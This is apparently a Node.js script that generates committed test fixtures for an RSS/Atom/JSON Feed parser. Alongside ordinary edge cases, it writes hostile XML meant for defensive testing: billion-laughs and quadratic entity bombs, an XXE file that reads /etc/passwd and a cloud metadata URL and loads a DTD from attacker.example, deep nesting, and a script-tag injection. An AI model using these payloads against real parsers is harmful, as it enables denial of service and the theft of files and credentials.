// Spike 0009: writes the synthetic fixtures (committed) into ./fixtures.
//   node spikes/feeds/local/gen-fixtures.mjs
// The real feeds are fetched separately by fetch-real.sh and are not committed.
import { writeFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";

const dir = join(dirname(fileURLToPath(import.meta.url)), "fixtures");
const write = (name, text) => writeFileSync(join(dir, name), text);

// Atom with xml:base on the feed and on an entry, relative hrefs and relative
// links inside escaped HTML content.
write(
  "synthetic-xml-base.atom.xml",
  `<?xml version="1.0" encoding="utf-8"?>
<feed xmlns="http://www.w3.org/2005/Atom" xml:base="https://blog.example.org/">
  <title>Relative links</title>
  <id>tag:blog.example.org,2026:feed</id>
  <updated>2026-12-01T10:00:00Z</updated>
  <link rel="self" href="feed.xml"/>
  <link rel="alternate" href="/"/>
  <entry>
    <id>tag:blog.example.org,2026:post-1</id>
    <title>Post one</title>
    <updated>2026-12-01T10:00:00Z</updated>
    <published>2026-11-30T09:00:00+01:00</published>
    <link rel="alternate" href="posts/one/"/>
    <link rel="enclosure" href="media/one.mp3" type="audio/mpeg" length="12345"/>
    <summary>Summary of one.</summary>
    <content type="html">&lt;p&gt;Read &lt;a href="../two/"&gt;the next post&lt;/a&gt; &amp;amp; more.&lt;/p&gt;</content>
  </entry>
  <entry xml:base="https://other.example.org/archive/2026/">
    <id>tag:blog.example.org,2026:post-2</id>
    <title type="xhtml"><div xmlns="http://www.w3.org/1999/xhtml">Post <em>two</em></div></title>
    <updated>2026-12-02T10:00:00Z</updated>
    <link href="two.html"/>
    <content type="xhtml"><div xmlns="http://www.w3.org/1999/xhtml"><p>Inline <b>XHTML</b> body.</p></div></content>
  </entry>
</feed>
`,
);

// RSS 2.0 with no guid, a relative link, a two-digit-year RFC 822 date and an
// item with only a description.
write(
  "synthetic-no-guid.rss.xml",
  `<?xml version="1.0" encoding="UTF-8"?>
<rss version="2.0" xmlns:content="http://purl.org/rss/1.0/modules/content/">
  <channel>
    <title>No guid</title>
    <link>https://news.example.org/</link>
    <description>Items without guid</description>
    <ttl>120</ttl>
    <item>
      <title>First</title>
      <link>/2026/12/first</link>
      <pubDate>Tue, 01 Dec 26 10:00:00 GMT</pubDate>
      <description>&lt;p&gt;Escaped &lt;b&gt;HTML&lt;/b&gt; description&lt;/p&gt;</description>
      <content:encoded><![CDATA[<p>Full <i>content</i> with <script>alert(1)</script> and <a href="/x">a link</a>.</p>]]></content:encoded>
      <enclosure url="http://news.example.org/a.mp3" length="999" type="audio/mpeg"/>
    </item>
    <item>
      <description>Only a description, no title, no link.</description>
      <pubDate>not a date</pubDate>
    </item>
  </channel>
</rss>
`,
);

// Not well-formed: an unclosed element, a bare ampersand and a mismatched end tag.
write(
  "synthetic-invalid.xml",
  `<?xml version="1.0"?>
<rss version="2.0"><channel><title>Broken & bad</title>
<item><title>One</title><link>https://x.example.org/1</link></itm>
<item><title>Two
</channel>
`,
);

// Not a feed at all: an HTML page served where the feed used to be.
write("synthetic-html-page.xml", "<!doctype html><html><head><title>Moved</title></head><body>Gone</body></html>\n");

// ~2 MiB RSS: 200 items of ~10 KiB HTML each in content:encoded.
{
  const para = "<p>Lorem ipsum dolor sit amet, <a href=\"https://big.example.org/x\">consectetur</a> adipiscing elit &amp; more.</p>\n";
  const body = para.repeat(Math.ceil(10_200 / para.length));
  const items = [];
  for (let i = 0; i < 200; i++) {
    items.push(`<item><title>Item ${i}</title><link>https://big.example.org/${i}</link><guid isPermaLink="false">big-${i}</guid><pubDate>Tue, 01 Dec 2026 10:00:00 GMT</pubDate><description>Summary ${i}</description><content:encoded><![CDATA[${body}]]></content:encoded></item>`);
  }
  write(
    "synthetic-2mib.rss.xml",
    `<?xml version="1.0" encoding="UTF-8"?>\n<rss version="2.0" xmlns:content="http://purl.org/rss/1.0/modules/content/"><channel><title>Big</title><link>https://big.example.org/</link><description>Big</description>\n${items.join("\n")}\n</channel></rss>\n`,
  );
}

// ~2 MiB RSS with 20,000 tiny items (many nodes rather than big strings).
{
  const items = [];
  for (let i = 0; i < 14_000; i++) items.push(`<item><title>t${i}</title><link>https://many.example.org/${i}</link><guid>g${i}</guid><description>d ${i} lorem ipsum dolor sit</description></item>`);
  write(
    "synthetic-2mib-many-items.rss.xml",
    `<?xml version="1.0"?>\n<rss version="2.0"><channel><title>Many</title><link>https://many.example.org/</link><description>Many</description>\n${items.join("\n")}\n</channel></rss>\n`,
  );
}

// Billion laughs: 10 levels of 10 references, 10^9 "lol" if expanded.
{
  const ents = ['<!ENTITY lol0 "lol">'];
  for (let i = 1; i <= 9; i++) ents.push(`<!ENTITY lol${i} "${`&lol${i - 1};`.repeat(10)}">`);
  write(
    "attack-billion-laughs.rss.xml",
    `<?xml version="1.0"?>\n<!DOCTYPE rss [\n${ents.join("\n")}\n]>\n<rss version="2.0"><channel><title>&lol9;</title><link>https://lol.example.org/</link><description>x</description><item><title>&lol9;</title><description>&lol9;</description><guid>lol</guid></item></channel></rss>\n`,
  );
}

// Quadratic blowup: one 100 KB entity referenced 20,000 times (2 GB if expanded).
{
  const refs = "&a;".repeat(20_000);
  write(
    "attack-quadratic.rss.xml",
    `<?xml version="1.0"?>\n<!DOCTYPE rss [<!ENTITY a "${"x".repeat(100_000)}">]>\n<rss version="2.0"><channel><title>q</title><link>https://q.example.org/</link><description>q</description><item><title>q</title><description>${refs}</description><guid>q</guid></item></channel></rss>\n`,
  );
}

// External entities: a local file and a URL.
write(
  "attack-xxe.rss.xml",
  `<?xml version="1.0"?>
<!DOCTYPE rss [
  <!ENTITY file SYSTEM "file:///etc/passwd">
  <!ENTITY remote SYSTEM "http://169.254.169.254/latest/meta-data/">
  <!ENTITY % param SYSTEM "http://attacker.example/evil.dtd">
  %param;
]>
<rss version="2.0"><channel><title>xxe</title><link>https://xxe.example.org/</link><description>x</description>
<item><title>&file;</title><description>&remote;</description><guid>xxe</guid></item></channel></rss>
`,
);

// DOCTYPE SYSTEM (external DTD subset) with no internal subset.
write(
  "attack-doctype-system.rss.xml",
  `<?xml version="1.0"?>
<!DOCTYPE rss SYSTEM "http://attacker.example/rss.dtd">
<rss version="2.0"><channel><title>dtd &amp; &nbsp; &copy;</title><link>https://dtd.example.org/</link><description>x</description>
<item><title>t</title><guid>dtd</guid></item></channel></rss>
`,
);

// Deep nesting: 100,000 nested elements inside an item description.
write(
  "attack-deep-nesting.rss.xml",
  `<?xml version="1.0"?>\n<rss version="2.0"><channel><title>deep</title><link>https://deep.example.org/</link><description>x</description><item><title>t</title><guid>deep</guid><description>${"<a>".repeat(100_000)}${"</a>".repeat(100_000)}</description></item></channel></rss>\n`,
);

// JSON Feed 1.1 with a numeric id, an item with no id, relative url and attachments.
write(
  "synthetic-jsonfeed-1.1.json",
  JSON.stringify(
    {
      version: "https://jsonfeed.org/version/1.1",
      title: "JSON synthetic",
      home_page_url: "https://json.example.org/",
      feed_url: "https://json.example.org/feed.json",
      items: [
        { id: 42, url: "/posts/42", title: "Numeric id", content_html: "<p>Hello <b>world</b></p>", date_published: "2026-12-01T10:00:00Z", attachments: [{ url: "https://json.example.org/a.mp3", mime_type: "audio/mpeg", size_in_bytes: 100 }] },
        { url: "https://json.example.org/no-id", content_text: "No id at all" },
      ],
    },
    null,
    2,
  ),
);
